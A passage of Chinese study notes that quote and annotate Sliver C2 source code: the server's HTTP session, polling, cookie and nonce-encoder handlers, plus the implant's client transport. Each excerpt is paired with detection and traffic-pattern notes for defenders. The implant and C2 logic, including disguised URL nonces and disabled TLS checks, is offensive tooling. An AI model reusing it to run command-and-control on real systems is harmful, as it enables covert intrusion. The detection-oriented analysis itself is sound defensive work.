条件：只读对照；本段不含网络动作，不需要数据库或 Sliver 运行时。
检测/噪声：URL 查询串里出现“长度等于 `NonceQueryLength`（默认 1）的随机参数名 + 夹 0–2 个字母的十进制串”，路径段里也可能混入数字串；缺 nonce 时服务端 WARN 日志 `Nonce not found in request`，会在服务端内部日志留下探测痕迹。
第四段摘录 [server/c2/http.go](../../Sliver/server/c2/http.go) 第 539–590 行的 `mainHandler`、`authenticatedHandler`、`anonymousHandler`，说明请求如何按 Cookie 会话分流，以及“已认证但无有效 nonce”为何变成关闭会话：
```go
// 摘自 ../../Sliver/server/c2/http.go 第 539–590 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
func (s *SliverHTTPC2) mainHandler(resp http.ResponseWriter, req *http.Request) {

	// Check if the requests matches an existing session
	httpSession := s.getHTTPSession(req)
	if httpSession != nil {
		s.authenticatedHandler(resp, req, httpSession)
		return
	} else {
		s.anonymousHandler(resp, req)
		return
	}
}

func (s *SliverHTTPC2) authenticatedHandler(resp http.ResponseWriter, req *http.Request, session *HTTPSession) {
	// Poll, session and close requests
	c2Config, err := db.LoadHTTPC2ConfigByName(session.C2Profile)
	if err != nil {
		httpLog.Debugf("Failed to resolve http profile %s", err)
		return
	}

	encoder, err := getEncoder(req.URL, c2Config)
	if err != nil {
		s.closeHandler(resp, req, session) // 注：拿着有效会话 Cookie 但 nonce 选不出编码器 → 视为关闭
		return
	}

	if req.Method == http.MethodPost {
		s.sessionHandler(resp, req, session, c2Config, encoder)
		return
	} else if req.Method == http.MethodGet {
		s.pollHandler(resp, req, session, encoder)
		return
	} else {
		// unsupported http method
		s.defaultHandler(resp, req)
		return
	}
}

func (s *SliverHTTPC2) anonymousHandler(resp http.ResponseWriter, req *http.Request) {
	// start session and staging requests

	encoder, err := getEncoder(req.URL, nil)
	if err != nil {
		s.stagerHandler(resp, req) // 注：可能返回 stage 载荷或回退 defaultHandler
		return
	} else {
		s.startSessionHandler(resp, req, encoder)
		return
	}
}
```
条件：只读对照；不在真实或未授权环境复现关闭会话与 staging 行为。
检测/噪声：已认证请求只要 nonce 失效就会触发 `closeHandler`（清 Cookie、移除会话、回 202），客户端随后用旧 Cookie 再请求会落入匿名分支并得到 404 或静态站点内容；因此“202 后紧跟 404”是该实现的正常序列，不应单独判为攻击成功。
第五段摘录 [server/c2/http.go](../../Sliver/server/c2/http.go) 第 592–675 行的 `startSessionHandler`，说明匿名握手的读体上限、摘要查表、Age 解包、protobuf 解析、会话建立、会话 ID 加密回传与 Cookie 设置：
```go
// 摘自 ../../Sliver/server/c2/http.go 第 592–675 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
func (s *SliverHTTPC2) startSessionHandler(resp http.ResponseWriter, req *http.Request, encoder sliverEncoders.Encoder) {
	httpLog.Debug("Start http session request")

	body, err := io.ReadAll(&io.LimitedReader{
		R: req.Body,
		N: int64(DefaultMaxUnauthBodyLength), // 注：匿名体上限 8 MiB，超限被截断而不报错
	})
	if err != nil {
		httpLog.Errorf("Failed to read body %s", err)
		s.defaultHandler(resp, req)
		return
	}
	data, err := decodeReqBodyWithMaxLen(encoder, body, int64(DefaultMaxUnauthBodyLength)) // 注：编码器解码（含解压）并限长
	if err != nil {
		httpLog.Errorf("Failed to decode body %s", err)
		s.defaultHandler(resp, req)
		return
	}
	if len(data) < 32 {
		httpLog.Warn("Invalid data length")
		s.defaultHandler(resp, req)
		return
	}

	var publicKeyDigest [32]byte
	copy(publicKeyDigest[:], data[:32]) // 注：前 32 字节是植入体构建公钥摘要，不是随机 nonce
	implantBuild, err := db.ImplantBuildByPublicKeyDigest(publicKeyDigest)
	if err != nil || implantBuild == nil {
		httpLog.Warn("Unknown public key")
		s.defaultHandler(resp, req)
		return
	}

	implantConfig, err := db.ImplantConfigByID(implantBuild.ImplantConfigID)
	if err != nil || implantConfig == nil {
		httpLog.Warn("Unknown implant config")
		s.defaultHandler(resp, req)
		return
	}

	serverKeyPair := cryptography.AgeServerKeyPair()
	sessionInitData, err := cryptography.AgeKeyExFromImplant(serverKeyPair.Private, implantBuild.PeerPrivateKey, data[32:]) // 注：用服务端 Age 私钥与植入体 peer 私钥解出 data[32:]
	if err != nil {
		httpLog.Error("age key exchange decryption failed")
		s.defaultHandler(resp, req)
		return
	}
	sessionInit := &sliverpb.HTTPSessionInit{}
	err = proto.Unmarshal(sessionInitData, sessionInit) // 注：握手体同样是 protobuf，但外层多一层 Age 密文
	if err != nil {
		httpLog.Error("Failed to decode session init")
		return // 注：此处无响应体直接返回
	}

	httpSession := newHTTPSession()
	sKey, err := cryptography.KeyFromBytes(sessionInit.Key)
	if err != nil {
		httpLog.Error("Failed to convert bytes to session key")
		return // 注：同样无响应体直接返回
	}
	httpSession.CipherCtx = cryptography.NewCipherContext(sKey)
	httpSession.ImplantConn = core.NewImplantConnection("http(s)", getRemoteAddr(req))
	httpSession.C2Profile = implantConfig.HTTPC2ConfigName
	s.addHTTPSession(httpSession)
	httpLog.Infof("Started new session with http session id: %s", httpSession.ID) // 注：调试/信息日志明文记录会话 ID

	responseCiphertext, err := httpSession.CipherCtx.Encrypt([]byte(httpSession.ID)) // 注：响应体 = 加密后的 32 字符会话 ID
	if err != nil {
		httpLog.Info("Failed to encrypt session identifier")
		httpSession.ImplantConn.Close()
		s.defaultHandler(resp, req)
		return
	}
	http.SetCookie(resp, &http.Cookie{
		Domain:   s.ServerConf.Domain,
		Name:     s.getCookieName(implantConfig.HTTPC2ConfigName),
		Value:    httpSession.ID,
		Secure:   false,
		HttpOnly: true,
	})
	s.noCacheHeader(resp)
	respData, _ := encoder.Encode(responseCiphertext) // 注：同一编码器编码后写出，未显式设状态码即 200
	resp.Write(respData)
}
```
条件：只读对照；不启动 Sliver 服务端、不生成真实植入体或 Age 密钥。
检测/噪声：握手是匿名 POST，URL 带随机 nonce 参数；成功响应 `200`、`Set-Cookie`（`HttpOnly`、无 `Secure`、无 `Max-Age`/`Expires`）与 `Cache-Control: no-store, no-cache, must-revalidate`，响应体是高熵密文的编码结果；失败时回退为静态站内容或 `404`，因此单一 404 不能区分“无此路径”和“解析失败”。
第六段摘录 [server/c2/http.go](../../Sliver/server/c2/http.go) 第 681–727 行的 `sessionHandlerWithHandlers`，说明已认证 POST 的解码→解密→protobuf 解包→按 `ID`/`Type` 分发→`202` 空响应，以及连接关闭检查：
```go
// 摘自 ../../Sliver/server/c2/http.go 第 681–727 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
func (s *SliverHTTPC2) sessionHandlerWithHandlers(resp http.ResponseWriter, req *http.Request, httpSession *HTTPSession, c2profile *clientpb.HTTPC2Config, encoder sliverEncoders.Encoder, handlers map[uint32]sliverHandlers.ServerHandler) {
	httpLog.Debug("Session request")
	select {
	case <-httpSession.ImplantConn.Done(): // 注：连接已关闭则移除会话并直接返回，不写响应
		s.HTTPSessions.RemoveIf(httpSession.ID, httpSession)
		return
	default:
	}
	httpSession.ImplantConn.UpdateLastMessage()

	plaintext, err := s.readReqBody(httpSession, resp, req, c2profile, encoder) // 注：读体→解码→解密，失败时内部已回调 defaultHandler
	if err != nil {
		httpLog.Warnf("Failed to decode request body: %s", err)
		s.defaultHandler(resp, req)
		return
	}
	envelope := &sliverpb.Envelope{}
	err = proto.Unmarshal(plaintext, envelope) // 注：解密后的明文是 Envelope protobuf
	if err != nil {
		httpLog.Warnf("Failed to decode request body: %s", err)
		s.defaultHandler(resp, req)
		return
	}
	select {
	case <-httpSession.ImplantConn.Done():
		s.HTTPSessions.RemoveIf(httpSession.ID, httpSession)
		return
	default:
	}

	if envelope.ID != 0 {
		httpSession.ImplantConn.DeliverResponse(envelope) // 注：非零 ID = 对某个同步请求的响应
	} else if handler, ok := handlers[envelope.Type]; ok {
		respEnvelope := handler(httpSession.ImplantConn, envelope.Data) // 注：任务处理器表见 server/handlers/handlers.go:237-255
		if respEnvelope != nil {
			go func() {
				if err := httpSession.ImplantConn.SendEnvelope(respEnvelope, core.DefaultImplantSendTimeout); err != nil {
					httpSession.ImplantConn.Close()
				}
			}()
		}
	}
	// A successful POST is also the implant's transport-level retirement
	// acknowledgement. Emit it only after synchronous dispatch has admitted the
	// envelope so the implant can bound how far later concurrent POSTs overtake it.
	resp.WriteHeader(http.StatusAccepted) // 注：202，无响应体；响应信封留给之后的 GET 取走
}
```
条件：只读对照；不执行处理器、不构造或投递真实任务信封。
检测/噪声：每次成功 POST 固定返回 `202` 空体；`DeliverResponse` 只投给同步等待者（`connnection.go:267` 起），`SendEnvelope` 经 `Send` 通道投递并在 10 秒超时或连接关闭时失败（`connnection.go:203-265`）；`Type` 未知时静默忽略但仍回 202，因此客户端不能靠状态码判断任务是否被识别。
第七段摘录 [server/c2/http.go](../../Sliver/server/c2/http.go) 第 729–812 行的 `pollHandler`、`readReqBody`、`decodeReqBodyWithMaxLen`、`getServerPollTimeout`，说明 GET 长轮询如何取走信封并加密编码写回、读体如何限长解码与解密、等待超时如何计算：
```go
// 摘自 ../../Sliver/server/c2/http.go 第 729–812 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
func (s *SliverHTTPC2) pollHandler(resp http.ResponseWriter, req *http.Request, httpSession *HTTPSession, encoder sliverEncoders.Encoder) {
	httpLog.Debug("Poll request")
	httpSession.ImplantConn.UpdateLastMessage()

	select {
	case <-httpSession.ImplantConn.Done():
		s.HTTPSessions.RemoveIf(httpSession.ID, httpSession)
		return
	case envelope := <-httpSession.ImplantConn.Send: // 注：取外发队列中的 Envelope
		select {
		case <-httpSession.ImplantConn.Done():
			s.HTTPSessions.RemoveIf(httpSession.ID, httpSession)
			return
		default:
		}
		if envelope == nil {
			return
		}
		resp.WriteHeader(http.StatusOK)
		envelopeData, _ := proto.Marshal(envelope)
		ciphertext, err := httpSession.CipherCtx.Encrypt(envelopeData)
		if err != nil {
			httpLog.Errorf("Failed to encrypt message %s", err)
			ciphertext = []byte{} // 注：加密失败仍回 200，但密文为空
		}
		s.noCacheHeader(resp) // 注：在 WriteHeader(200) 之后调用，按 net/http 文档此时改 Header 不生效
		respData, _ := encoder.Encode(ciphertext)
		resp.Write(respData)
	case <-req.Context().Done():
		httpLog.Debug("Poll client hang up")
		return
	case <-time.After(s.getServerPollTimeout()):
		httpLog.Debug("Poll time out")
		resp.WriteHeader(http.StatusNoContent)
		s.noCacheHeader(resp) // 注：同样位于 WriteHeader 之后
		resp.Write([]byte{})
	}
}

func (s *SliverHTTPC2) readReqBody(httpSession *HTTPSession, resp http.ResponseWriter, req *http.Request, c2profile *clientpb.HTTPC2Config, encoder sliverEncoders.Encoder) ([]byte, error) {

	body, err := io.ReadAll(&io.LimitedReader{
		R: req.Body,
		N: int64(DefaultMaxBodyLength), // 注：已认证体上限 2 GiB
	})
	if err != nil {
		httpLog.Warnf("Failed to read request body %s", err)
		return nil, err
	}

	data, err := decodeReqBodyWithMaxLen(encoder, body, int64(DefaultMaxBodyLength))
	if err != nil {
		httpLog.Warnf("Failed to decode body %s", err)
		s.defaultHandler(resp, req) // 注：解码失败已写 404/静态页
		return nil, ErrDecodeFailed
	}
	plaintext, err := httpSession.CipherCtx.Decrypt(data) // 注：解密在解码之后
	if err != nil {
		httpLog.Warnf("Decryption failure %s", err)
		s.defaultHandler(resp, req) // 注：解密失败同样写 404/静态页
		return nil, ErrDecryptFailed
	}
	return plaintext, err
}

func decodeReqBodyWithMaxLen(encoder sliverEncoders.Encoder, body []byte, maxDecodedLen int64) ([]byte, error) {
	if limitedDecoder, ok := encoder.(sliverEncoders.LimitedDecoder); ok { // 注：实现了限长接口就走带上限解码
		return limitedDecoder.DecodeWithMaxLen(body, maxDecodedLen)
	}
	return encoder.Decode(body)
}

func (s *SliverHTTPC2) getServerPollTimeout() time.Duration {
	min := s.ServerConf.LongPollTimeout
	max := s.ServerConf.LongPollTimeout + s.ServerConf.LongPollJitter
	timeout := float64(min) + util.Float64()*(float64(max)-float64(min)) // 注：[LongPollTimeout, +LongPollJitter] 间随机
	pollTimeout := time.Duration(int64(timeout))
	if pollTimeout < minPollTimeout {
		httpLog.Warnf("Poll timeout is too short, using default minimum %v", minPollTimeout)
		pollTimeout = minPollTimeout
	}
	httpLog.Debugf("Poll timeout: %s", pollTimeout)
	return pollTimeout
}
```
条件：只读对照；`util/encoders` 未归档，`LimitedDecoder` 的具体限长实现与 gzip 解压细节不在本摘录内，需另行核对。
检测/噪声：长轮询成功为 `200` 且响应体是高熵编码串；无待发信封时等约 1–2 秒回 `204` 空体（正常心跳/空闲形态）；服务端 `noCacheHeader` 在写状态码后调用可能不生效，抓包时不要假设轮询响应一定带 `Cache-Control`；客户端挂断不写任何响应。
第八段摘录 [server/c2/http.go](../../Sliver/server/c2/http.go) 第 814–825、866–895 行的 `closeHandler`、`getHTTPSession`、`newHTTPSession`、`newHTTPSessionID`，说明 Cookie 值如何查会话、关闭时如何清 Cookie 与分配 32 位十六进制会话 ID：
```go
// 摘自 ../../Sliver/server/c2/http.go 第 814–825、866–895 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
func (s *SliverHTTPC2) closeHandler(resp http.ResponseWriter, req *http.Request, httpSession *HTTPSession) {
	httpLog.Debug("Close request")
	for _, cookie := range req.Cookies() { // 注：请求里的每个 Cookie 都原样回写为过期
		cookie.MaxAge = -1
		http.SetCookie(resp, cookie)
	}
	s.HTTPSessions.RemoveIf(httpSession.ID, httpSession)
	if httpSession.ImplantConn != nil {
		httpSession.ImplantConn.Close()
	}
	resp.WriteHeader(http.StatusAccepted) // 注：202，无响应体
}

func (s *SliverHTTPC2) getHTTPSession(req *http.Request) *HTTPSession {
	for _, cookie := range req.Cookies() {
		httpSession := s.HTTPSessions.Get(cookie.Value) // 注：只用 Cookie 值查表，不看 Cookie 名
		if httpSession != nil {
			select {
			case <-httpSession.ImplantConn.Done():
				s.HTTPSessions.RemoveIf(httpSession.ID, httpSession)
				return nil
			default:
			}
			httpSession.ImplantConn.UpdateLastMessage()
			return httpSession
		}
	}
	return nil // No valid cookie names
}

func newHTTPSession() *HTTPSession {
	return &HTTPSession{
		ID:      newHTTPSessionID(),
		Started: time.Now(),
	}
}

// newHTTPSessionID - Get a 128bit session ID
func newHTTPSessionID() string {
	buf := make([]byte, 16)
	rand.Read(buf)
	return hex.EncodeToString(buf) // 注：16 字节随机数 → 32 位小写十六进制
}
```
条件：只读对照；不在未授权环境伪造 Cookie 或探测会话。
检测/噪声：任何请求只要有一个 Cookie 的值等于活动会话 ID 就会被当作已认证（Cookie 名任意）；关闭响应会为请求中所有 Cookie 写 `Max-Age=0`/过期属性并回 `202`，属于明显的会话清理信号；会话 ID 为高熵 32 位十六进制且每次握手变化。
第九段摘录 [server/c2/envelope_reader.go](../../Sliver/server/c2/envelope_reader.go) 第 8–69 行的 `readSocketEnvelopeData`（被 `mtls.go:398`、`wireguard.go:513` 调用），说明大信封在内存阈值以上如何落临时文件、分块读取并在返回前删除：
```go
// 摘自 ../../Sliver/server/c2/envelope_reader.go 第 8–69 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
const (
	// socketEnvelopeDiskSpoolThreshold is the point where envelope payloads are
	// streamed to disk first to avoid large attacker-triggered allocations.
	socketEnvelopeDiskSpoolThreshold = 64 * 1024 * 1024 // 注：64 MiB 以上才落盘

	// socketEnvelopeReadChunkSize bounds peak in-memory usage while reading large
	// envelopes from the network.
	socketEnvelopeReadChunkSize = 1 * 1024 * 1024 // 注：落盘时每次读 1 MiB
)

func readSocketEnvelopeData(reader io.Reader, dataLength int, inMemoryLimit int) ([]byte, error) {
	if dataLength <= inMemoryLimit {
		dataBuf := make([]byte, dataLength)
		if _, err := io.ReadFull(reader, dataBuf); err != nil {
			return nil, err
		}
		return dataBuf, nil
	}

	tmpFile, err := os.CreateTemp("", "sliver-envelope-*") // 注：系统临时目录，前缀 sliver-envelope-
	if err != nil {
		return nil, err
	}
	tmpPath := tmpFile.Name()
	defer func() {
		_ = tmpFile.Close()
		_ = os.Remove(tmpPath) // 注：正常或出错返回都会删除临时文件
	}()

	chunkSize := socketEnvelopeReadChunkSize
	if dataLength < chunkSize {
		chunkSize = dataLength
	}
	chunkBuf := make([]byte, chunkSize)

	remaining := dataLength
	for remaining > 0 {
		nextRead := chunkSize
		if remaining < nextRead {
			nextRead = remaining
		}

		if _, err := io.ReadFull(reader, chunkBuf[:nextRead]); err != nil {
			return nil, err
		}
		if _, err := tmpFile.Write(chunkBuf[:nextRead]); err != nil {
			return nil, err
		}

		remaining -= nextRead
	}

	if _, err := tmpFile.Seek(0, io.SeekStart); err != nil {
		return nil, err
	}

	dataBuf := make([]byte, dataLength) // 注：最终仍整段读回内存
	if _, err := io.ReadFull(tmpFile, dataBuf); err != nil {
		return nil, err
	}
	return dataBuf, nil
}
```
条件：仅用于静态对照 socket 路径的读取实现；HTTP 路径不调用本函数，不把“落盘分块”误写成 HTTP 行为。
检测/噪声：主机侧若发生大于 64 MiB 的 mTLS/WireGuard 信封读取，会在系统临时目录短暂出现 `sliver-envelope-*` 文件并随即删除，可能被文件审计捕获；HTTP 路径不产生该文件。
第十段摘录 [server/encoders/encoders.go](../../Sliver/server/encoders/encoders.go) 第 42–48、254–281 行的 `EncoderModulus`、`EncoderFromNonce`、`RandomEncoder`、`randomUint64`，说明 nonce 与编码器编号的数学关系及编号来源：
```go
// 摘自 ../../Sliver/server/encoders/encoders.go 第 42–48、254–281 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
const (

	// EncoderModulus - The modulus used to calculate the encoder ID from a C2 request nonce
	// *** IMPORTANT *** ENCODER IDs MUST BE LESS THAN THE MODULUS
	EncoderModulus = uint64(65537) // 注：编码器编号必须小于 65537
	MaxN           = uint64(9999999)
)

// EncoderFromNonce - Convert a nonce into an encoder
func EncoderFromNonce(nonce uint64) (uint64, encutil.Encoder, error) {
	encoderID := uint64(nonce) % EncoderModulus
	if encoderID == 0 {
		return 0, new(encutil.NoEncoder), nil // 注：取模为 0 即 NoEncoder（透传）
	}
	if encoder, ok := EncoderMap[encoderID]; ok {
		return encoderID, encoder, nil
	}
	return 0, nil, fmt.Errorf("invalid encoder id: %d", encoderID)
}

// RandomEncoder - Get a random nonce identifier and a matching encoder
func RandomEncoder() (uint64, encutil.Encoder) {
	keys := make([]uint64, 0, len(EncoderMap))
	for k := range EncoderMap {
		keys = append(keys, k)
	}
	encoderID := keys[util.Intn(len(keys))]
	nonce := (randomUint64(MaxN) * EncoderModulus) + encoderID // 注：nonce = 随机数×65537 + 编码器编号
	return nonce, EncoderMap[encoderID]
}

func randomUint64(max uint64) uint64 {
	buf := make([]byte, 8)
	rand.Read(buf)
	return binary.LittleEndian.Uint64(buf) % max
}
```
条件：只读对照；`EncoderMap` 的填充在 `encoders.go:131-162`（部分依赖未归档的 `util/encoders` 与数据库），本摘录未包含。
检测/噪声：静态源码不产生流量；同一客户端每次请求的编码器与 nonce 都随机变化（`RandomEncoder`），因此编码器形态（如 Base64 字母表、gzip 魔数）只能作为多次样本的统计特征。
第十一段摘录 [server/configs/http-c2.go](../../Sliver/server/configs/http-c2.go) 第 148–183、236–238 行的默认 profile 植入体/服务端取值与默认 Cookie 名列表开头，说明抓包所见的默认扩展名、参数长度、编码字符集与 Cookie 名称池：
```go
// 摘自 ../../Sliver/server/configs/http-c2.go 第 148–183、236–238 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
	implantConfig := clientpb.HTTPC2ImplantConfig{
		UserAgent:          "",
		ChromeBaseVersion:  DefaultChromeBaseVer,
		MacOSVersion:       DefaultMacOSVer,
		NonceQueryArgChars: "abcdefghijklmnopqrstuvwxyz", // 注：插入 nonce 的字母与随机参数名字符集
		NonceQueryLength:   1,                             // 注：查询参数名长度
		NonceMode:          "UrlParam", // Url or UrlParam
		ExtraURLParameters: httpC2UrlParameters,
		Headers:            httpC2Headers,
		MaxFileGen:         4,
		MinFileGen:         2,
		MaxPathGen:         4,
		MinPathGen:         2,
		MaxPathLength:      4,
		MinPathLength:      2,
		Extensions: []string{
			"js", "", "php", // 注：客户端每次随机挑扩展名与路径段
		},
		PathSegments: pathSegments,
	}

	// Server Config
	serverHeaders := []*clientpb.HTTPC2Header{
		{
			Method:      "GET",
			Name:        "Cache-Control",
			Value:       "no-store, no-cache, must-revalidate",
			Probability: 100,
		},
	}
	cookies := GenerateDefaultHTTPC2Cookies()
	serverConfig := clientpb.HTTPC2ServerConfig{
		RandomVersionHeaders: false, // 注：默认不随机 Server 头
		Headers:              serverHeaders,
		Cookies:              cookies,
	}

// Cookies 列表（第 236–318 行）开头：
	Cookies = []string{
		"JSESSIONID",
		"rememberMe",
		"authToken",
```
条件：只读对照默认配置生成函数；`PathSegments` 的生成见 `http-c2.go:206-230`（未在本段展开），实际 profile 可被用户替换，所有取值只代表默认 profile。
检测/噪声：默认扩展名只有 `js`、空串、`php` 三种，路径段 2–4 个、每段 2–4 字符、文件名 2–4 字符；但 `Extensions` 可配置，不能把特定扩展名表当硬签名；`UserAgent` 字段为模板内的变量，默认 profile 下具体值取决于命令行生成参数与模板，未在服务端配置中固定。
第十二段摘录 [sliver.proto](../../Sliver/protobuf/sliverpb/sliver.proto) 第 31–39 行的 `Envelope` 定义，说明信封字段编号、类型与“未知消息类型”标志：
```go
// 摘自 ../../Sliver/protobuf/sliverpb/sliver.proto 第 31–39 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
// Envelope - Used to encode implant<->server messages since we 
//            cannot use gRPC due to the various transports used.
message Envelope {
  int64 ID = 1;   // Envelope ID used to track request/response
  uint32 Type = 2; // Message type
  bytes Data = 3;  // Actual message data

  bool UnknownMessageType = 4; // Set if the implant did not understand the message
}
```
条件：只读对照协议定义；生成代码不在本卡构建范围内，辅助单元用手写 wire 编解码复现这四个字段。
检测/噪声：信封整体在会话密钥密文内，网络侧看不到字段名；服务端调试日志可能在解码失败时记录错误串（`http.go:700`），但默认不打印明文 `Data`。
第十三段摘录 [httpclient.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/httpclient.go) 第 180–231 行的 `SessionInit`、`NonceQueryArgument`，说明握手密钥的产生与包裹、nonce 的十进制字符串插入字母与随机参数名生成：
```go
// 摘自 ../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/httpclient.go 第 180–231 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
// SessionInit - Initialize the session
func (s *SliverHTTPClient) SessionInit() error {
	sKey := cryptography.RandomSymmetricKey() // 注：每个会话新生成对称密钥
	s.SessionCtx = cryptography.NewCipherContext(sKey)
	httpSessionInit := &pb.HTTPSessionInit{Key: sKey[:]}
	data, _ := proto.Marshal(httpSessionInit)

	encryptedSessionInit, err := cryptography.AgeKeyExToServer(data) // 注：用植入体内嵌的 server Age 公钥封装
	if err != nil {
		// {{if .Config.Debug}}
		log.Printf("Nacl encrypt failed %v", err)
		// {{end}}
		return err
	}
	err = s.establishSessionID(encryptedSessionInit)
	if err != nil {
		return err
	}
	return nil
}

// NonceQueryArgument - Adds a nonce query argument to the URL
func (s *SliverHTTPClient) NonceQueryArgument(uri *url.URL, value uint64) *url.URL {
	argValue := fmt.Sprintf("%d", value)
	for i := 0; i < util.Intn(3); i++ { // 注：插入 0、1 或 2 个字母
		index := util.Intn(len(argValue))
		char := string(NonceQueryArgChars[util.Intn(len(NonceQueryArgChars))])
		argValue = argValue[:index] + char + argValue[index:]
	}

	if NonceMode == "UrlParam" {
		values := uri.Query()
		var key string
		length, _ := strconv.Atoi(NonceQueryLength)
		for i := 0; i < length; i++ { // 注：默认 NonceQueryLength=1，参数名是随机单个 a-z 字母
			key += string(NonceQueryArgChars[util.Intn(len(NonceQueryArgChars))])
		}

		values.Add(string(key), argValue)
		uri.RawQuery = values.Encode() // 注：按参数名排序后 URL 编码
		return uri
	} else {
		segments := strings.Split(uri.Path, "/")
		extension := path.Ext(segments[len(segments)-1])
		index := util.Intn(len(segments))
		segments[index] = argValue // 注：路径模式下把 nonce 串替换进随机路径段并保留扩展名
		if index == len(segments)-1 {
			segments[index] += extension
		}
		uri.Path = strings.Join(segments, "/")
		return uri
	}
}
```
条件：只读对照；`{{if .Config.Debug}}` 是 Sliver 生成器模板标记，静态文件里保留原样，不代表本卡可编译。
检测/噪声：URL 中固定出现一个 `a-z` 单字母参数名，值为“十进制串中夹 0–2 个字母”；`values.Encode()` 会把查询参数按名字排序并做 URL 编码，多个参数时顺序可预测；`Accept-Encoding` 等由 Go 传输层自动添加的头与本函数无关。
第十四段摘录 [httpclient.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/httpclient.go) 第 437–556 行的 `ReadEnvelope`、`WriteEnvelope`，说明客户端 GET 轮询如何解码→解密→解包、POST 如何序列化→加密→编码→校验 `202`：
```go
// 摘自 ../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/httpclient.go 第 437–556 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
// ReadEnvelope - Perform an HTTP GET request
func (s *SliverHTTPClient) ReadEnvelope() (*pb.Envelope, error) {
	if s.Closed {
		return nil, ErrClosed
	}
	if s.SessionID == "" {
		return nil, errors.New("no session")
	}
	uri := s.parseSegments()
	nonce, encoder := encoders.RandomEncoder(0)
	s.NonceQueryArgument(uri, nonce)
	req := s.newHTTPRequest(http.MethodGet, uri, nil)
	// {{if .Config.Debug}}
	log.Printf("[http] GET -> %s", req.URL)
	// {{end}}
	resp, rawRespData, err := s.DoPoll(req)
	if err != nil {
		// {{if .Config.Debug}}
		log.Printf("[http] GET failed %v", err)
		// {{end}}
		return nil, err
	}
	if resp.StatusCode == http.StatusForbidden { // 注：服务端当前不返回 403，此处为兼容分支
		// {{if .Config.Debug}}
		log.Printf("Server responded with invalid session for %v", s.SessionID)
		// {{end}}
		return nil, errors.New("invalid session")
	}
	if resp.StatusCode == http.StatusNoContent { // 注：204 = 本轮无消息
		return nil, nil
	}
	if resp.StatusCode == http.StatusOK {
		var body []byte
		if 0 < len(rawRespData) {
			body, err = encoder.Decode(rawRespData) // 注：先用本次 GET 的编码器解码
			if err != nil {
				// {{if .Config.Debug}}
				log.Printf("[http] Decoding failed %s", err)
				// {{end}}
				return nil, err
			}
		}
		plaintext, err := s.SessionCtx.Decrypt(body) // 注：再解密
		if err != nil {
			return nil, err
		}
		envelope := &pb.Envelope{}
		err = proto.Unmarshal(plaintext, envelope) // 注：最后解包
		if err != nil {
			return nil, err
		}
		return envelope, nil
	}

	// {{if .Config.Debug}}
	log.Printf("[http] Unexpected status code %v", resp)
	// {{end}}
	return nil, ErrStatusCodeUnexpected
}

// WriteEnvelope - Perform an HTTP POST request
func (s *SliverHTTPClient) WriteEnvelope(envelope *pb.Envelope) error {
	if s.Closed {
		return ErrClosed
	}
	data, err := proto.Marshal(envelope)
	if err != nil {
		// {{if .Config.Debug}}
		log.Printf("[http] failed to encode request: %s", err)
		// {{end}}
		return err
	}
	if s.SessionID == "" {
		return errors.New("no session")
	}
	reqData, err := s.SessionCtx.Encrypt(data) // 注：先加密
	if err != nil {
		// {{if .Config.Debug}}
		log.Printf("[http] failed to encrypt request: %s", err)
		// {{end}}
		return err
	}

	uri := s.parseSegments()
	nonce, encoder := encoders.RandomEncoder(len(reqData))
	s.NonceQueryArgument(uri, nonce)
	encodedValue, _ := encoder.Encode(reqData) // 注：后编码（gzip 等压缩在这里发生）
	reader := bytes.NewReader(encodedValue)

	// {{if .Config.Debug}}
	log.Printf("[http] POST -> %s (%d bytes)", uri, len(reqData))
	// {{end}}

	req := s.newHTTPRequest(http.MethodPost, uri, reader)
	resp, err := s.driver.Do(req)
	// {{if .Config.Debug}}
	log.Printf("[http] POST request completed")
	// {{end}}
	if err != nil {
		if resp != nil {
			err = errors.Join(err, drainAndCloseHTTPResponse(resp))
		}
		// {{if .Config.Debug}}
		log.Printf("[http] request failed %v", err)
		// {{end}}
		return err
	}
	if resp == nil {
		return errors.New("empty HTTP POST response")
	}
	if err := drainAndCloseHTTPResponse(resp); err != nil {
		return fmt.Errorf("consume HTTP POST response: %w", err)
	}
	if resp.StatusCode != http.StatusAccepted { // 注：只接受 202
		// {{if .Config.Debug}}
		log.Printf("[http] non-202 response (%d): %v", resp.StatusCode, resp)
		// {{end}}
		return ErrStatusCodeUnexpected
	}
	return nil
}
```
条件：只读对照；不运行该客户端、不连接任何 C2 监听器。
检测/噪声：客户端对每轮 GET 都换一次编码器与 nonce，因此响应编码形态随请求变化；`204` 视为正常空轮询，`403` 进入 `invalid session` 错误，`202` 以外的 POST 响应都记为异常。
第十五段摘录 [gohttp.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/gohttp.go) 第 38–75、116–149 行的 `GoHTTPDriver` 与 `Jar`，说明客户端 TLS 校验被关闭、连接空闲超时极短、Cookie Jar 不按域/路径隔离：
```go
// 摘自 ../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/gohttp.go 第 38–75、116–149 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
// GoHTTPDriver - Pure Go HTTP driver
func GoHTTPDriver(origin string, secure bool, opts *HTTPOptions) (HTTPDriver, error) {
	var transport *http.Transport
	tlsConfig := &tls.Config{
		InsecureSkipVerify: true, // We don't care about the HTTP(S) layer certs
	}
	// {{if .Config.Debug}}
	if cryptography.TLSKeyLogger != nil {
		tlsConfig.KeyLogWriter = cryptography.TLSKeyLogger
	}
	// {{end}}
	if !secure {
		transport = &http.Transport{
			IdleConnTimeout:     time.Millisecond,
			Dial:                proxy.Direct.Dial,
			TLSHandshakeTimeout: opts.TlsTimeout,
			TLSClientConfig:     tlsConfig,
		}
	} else {
		transport = &http.Transport{
			IdleConnTimeout: time.Millisecond,
			Dial: (&net.Dialer{
				Timeout: opts.NetTimeout,
